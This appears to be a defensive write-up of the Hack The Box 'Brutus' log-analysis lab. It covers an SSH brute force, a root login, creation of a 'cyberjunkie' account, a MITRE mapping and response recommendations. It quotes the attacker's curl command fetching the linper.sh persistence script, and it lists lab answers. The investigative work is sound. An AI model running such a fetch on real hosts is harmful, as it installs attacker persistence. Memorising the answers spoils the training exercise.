# HTB Sherlock: Brutus

**Category:** Linux log analysis / incident investigation  
**Difficulty:** Very Easy  
**Evidence described by the challenge:** `auth.log`, `wtmp`, and a supplied `utmp.py` parser  
**Status:** Initial case study drafted from the completed Sherlock task results. Raw `auth.log` and `wtmp` parsing still needs to be independently reproduced before this report is treated as fully validated.

[Back to repository index](../README.md)

## Scope

This report covers the HTB Sherlock Brutus lab: a Linux host subjected to SSH brute-force activity, followed by interactive access, local account creation, and a post-compromise script download. Findings are drawn from the completed task results and are marked pending independent validation against the raw `auth.log` and `wtmp` records.

## Executive summary

Per the completed Hack The Box task results, the Brutus Sherlock simulates a Linux server exposed to SSH brute-force activity. This investigation documents the reported authentication events and session artefacts, with independent raw-log validation still pending.

The completed task results indicate that the attacker obtained access to the `root` account, later established an interactive SSH session, created a new account named `cyberjunkie`, and used that account as part of a persistence strategy. The task result maps this account-creation activity to MITRE ATT&CK **T1136.001 – Create Account: Local Account**.

## Investigation objectives

1. Identify the source address associated with the SSH brute-force activity.
2. Determine which account was successfully accessed.
3. Correlate authentication records with session records.
4. Identify the additional account created during the intrusion.
5. Map the observed persistence behaviour to MITRE ATT&CK.
6. Record defensive recommendations based on the observed activity.

## Evidence and tools

| Evidence / tool | Purpose |
|---|---|
| `auth.log` | Review SSH authentication successes and failures, session activity, and account-related events. |
| `wtmp` | Correlate recorded login sessions and session metadata. |
| Supplied `utmp.py` | Python parser for fixed-size Linux utmp records; useful for interpreting session artefacts. |

The original challenge archives are not included in this repository. The report is based on the completed task results visible in the learner's HTB Sherlock completion screen. The encrypted `auth.log` and `wtmp` archive members have not yet been independently parsed in this working environment; therefore, the findings below are attributed to the completed task results and marked for reproducibility review.

## Key findings

| Item | Finding | Source | Confidence |
|---|---|---|---|
| Brute-force source | `65.2.161.68` | HTB task result | Pending raw-log validation |
| Account successfully accessed | `root` | HTB task result | Pending raw-log validation |
| First SSH session time | `2024-03-06 06:37:24` (UTC) | HTB task result | Pending raw-log validation |
| Interactive login time | `2024-03-06 08:32:45` (UTC) | HTB task result | Pending raw-log validation |
| SSH session number | `37` | HTB task result | Pending raw-log validation |
| Additional account created | `cyberjunkie` | HTB task result | Pending raw-log validation |
| Persistence technique | MITRE ATT&CK `T1136.001` – Create Account: Local Account | HTB task result | Pending raw-log validation |
| Post-compromise command | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` | HTB task result | Command observed; execution not established |

## Event timeline

See [timeline.md](timeline.md).

## Analysis

### 1. Initial access

The authentication-log task identifies `65.2.161.68` as the source address associated with the SSH brute-force activity. The successful account identified by the task is `root`.

### 2. Session correlation

The challenge asks for the first SSH session time from `auth.log` and a separate manual-login timestamp from the `wtmp` artefact. The completed results report `2024-03-06 06:37:24` UTC for the first SSH session and `2024-03-06 08:32:45` UTC for the later interactive login. The session identifier associated with the attacker session is `37`.

These timestamps represent different questions in the Sherlock and should not be collapsed into a single login event.

### 3. Persistence

The task results identify a newly created account, `cyberjunkie`, and map the behaviour to `T1136.001`. Creating an additional local account can provide an attacker with another route to access a compromised system, particularly when the account is granted elevated privileges.

### 4. Post-compromise activity

The final task result records a `curl` command that retrieves a shell script from a GitHub-hosted raw-content URL. In an incident investigation, downloading a script after privileged access should be treated as suspicious until its contents, provenance, and execution context are examined. The command alone does not prove what the script did or whether it executed successfully.

## MITRE ATT&CK mapping

| Technique | Name | Evidence / rationale |
|---|---|---|
| T1110 | Brute Force | SSH brute-force activity observed against the host, sourced from `65.2.161.68`, culminating in a successful authentication. |
| T1078 | Valid Accounts | Successful authentication to the `root` account following brute-force activity. |
| T1136.001 | Create Account: Local Account | Creation of the `cyberjunkie` local account as a persistence action, per the completed Sherlock result. |

Techniques are mapped only where the completed task results provide supporting evidence. No additional ATT&CK technique is asserted without validating the underlying log records.

## Incident response recommendations

1. **Contain:** Restrict SSH access to trusted source networks or a managed access gateway; isolate the affected host if compromise is suspected.
2. **Credential response:** Rotate credentials for the compromised account and any credentials potentially exposed on the host. Review SSH keys and other authentication material.
3. **Account review:** Enumerate local users, groups, sudo privileges, SSH authorised keys, and recently modified account files. Disable or remove unauthorised accounts after preserving evidence.
4. **Persistence review:** Inspect startup mechanisms, scheduled jobs, systemd units, shell profiles, SSH configuration, and recently downloaded scripts.
5. **Scope:** Review authentication logs and session records across the relevant period and check other hosts for the same source address, account names, or indicators.
6. **Hardening:** Disable direct root SSH login where operationally possible, enforce key-based authentication, use MFA through an access gateway where supported, and apply rate-limiting / intrusion-prevention controls.
7. **Detection:** Alert on repeated SSH failures followed by success, direct root login, new local-account creation, and privileged account changes.

## Limitations and validation work

- The raw `auth.log` and `wtmp` contents have not yet been independently parsed in this report-writing environment.
- The timestamps above are reproduced from the learner's completed HTB task results; they have not been re-derived from the original records here.
- The downloaded script's contents and execution outcome are not established by the command string alone.
- The report intentionally omits the challenge archive and does not reproduce a full answer key.

### Reproducibility checklist

- [ ] Independently parse `auth.log` and confirm brute-force source `65.2.161.68` and successful `root` authentication.
- [ ] Independently parse `wtmp` and confirm session `37` and the interactive login timestamp.
- [ ] Confirm the `cyberjunkie` account-creation timestamp from account files or session records.
- [ ] Retrieve and inspect `linper.sh` contents; determine whether execution occurred.

## Lessons learned

- Authentication logs and session-accounting artefacts answer different investigative questions and should be correlated rather than treated as interchangeable.
- A successful SSH login after repeated failures is a high-value event for triage.
- New privileged local accounts are important persistence indicators.
- A command that downloads a script is an investigative lead; conclusions about its behaviour require examination of the script and execution evidence.

## References

- MITRE ATT&CK: [T1110 – Brute Force](https://attack.mitre.org/techniques/T1110/)
- MITRE ATT&CK: [T1078 – Valid Accounts](https://attack.mitre.org/techniques/T1078/)
- MITRE ATT&CK: [T1136.001 – Create Account: Local Account](https://attack.mitre.org/techniques/T1136/001/)
- Linux manual pages: `utmp(5)`, `wtmp(5)`, and `auth.log` documentation for the relevant distribution.
- Hack The Box Sherlock: Brutus (completed lab; challenge evidence remains subject to HTB's sharing rules).

[Back to top](#htb-sherlock-brutus)
